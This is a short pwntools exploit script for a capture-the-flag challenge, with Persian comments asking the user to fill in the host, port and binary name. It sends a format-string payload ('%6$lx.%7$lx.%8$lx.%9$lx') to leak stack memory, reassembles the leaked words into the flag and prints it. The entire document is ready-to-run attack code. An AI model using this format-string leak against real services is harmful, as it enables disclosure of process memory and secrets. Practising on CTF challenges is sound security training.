from pwn import *
import sys

context.arch = "amd64"

if "r" in sys.argv:
    p = remote("HOST", PORT)   # آدرس/پورت چالش رو خودت بذار
else:
    p = process("./chall")     # اسم باینری رو خودت بذار

payload = b"%6$lx.%7$lx.%8$lx.%9$lx"
p.sendline(payload)

p.recvuntil(b"Thanks ")
leak = p.recvline().strip().split(b".")

flag = b""
for part in leak:
    flag += p64(int(part, 16))

print(flag)
p.interactive()
